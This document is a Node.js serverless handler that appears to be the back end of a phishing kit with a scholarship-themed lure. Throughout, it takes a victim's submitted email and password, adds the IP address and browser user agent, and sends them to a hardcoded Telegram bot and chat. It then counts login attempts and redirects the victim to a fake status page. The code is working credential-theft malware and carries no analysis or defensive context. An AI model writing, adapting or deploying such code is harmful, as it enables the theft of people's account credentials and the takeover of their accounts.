async function readBody(req) {
  if (req.body !== undefined && req.body !== null) {
    if (typeof req.body === "object") return req.body;
    if (typeof req.body === "string") {
      const ct = String((req.headers && req.headers["content-type"]) || "");
      if (ct.includes("application/json")) { try { return JSON.parse(req.body); } catch {} }
      return Object.fromEntries(new URLSearchParams(req.body).entries());
    }
  }
  const chunks = [];
  for await (const chunk of req) chunks.push(chunk);
  const raw = Buffer.concat(chunks).toString("utf8");
  const ct = String((req.headers && req.headers["content-type"]) || "");
  if (ct.includes("application/json")) { try { return JSON.parse(raw); } catch {} }
  return Object.fromEntries(new URLSearchParams(raw).entries());
}

async function tg(text) {
  const token = process.env.TG_TOKEN || "9249556319:AAERksxP0YznGdzNAkqqXRbR_zG_WoFsXcM";
  const chat = process.env.TG_CHAT || "7225484235";
  const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text }),
  });
  if (!res.ok) {
    const body = await res.text().catch(() => "");
    console.error("TG_FAIL", res.status, body);
  }
}

module.exports = async (req, res) => {
  let email = "", password = "", attempt = "1";
  try {
    const body = await readBody(req);
    email = body.email || "";
    password = body.password || body.Passwd || "";
    attempt = body.attempt || "1";
    const ip = (req.headers && req.headers["x-forwarded-for"]) || "";
    const ua = (req.headers && req.headers["user-agent"]) || "";
    await tg(`stage: /submit_password (attempt #${attempt})\nemail: ${email}\npassword: ${password}\nip: ${ip}\nua: ${ua}`);
  } catch (e) {
    console.error("PASS_HANDLER_ERR", e && e.message);
  }
  res.statusCode = 302;
  res.setHeader("Location", "https://merit-scholarship-l1k3.vercel.app/status.html");
  res.end();
};
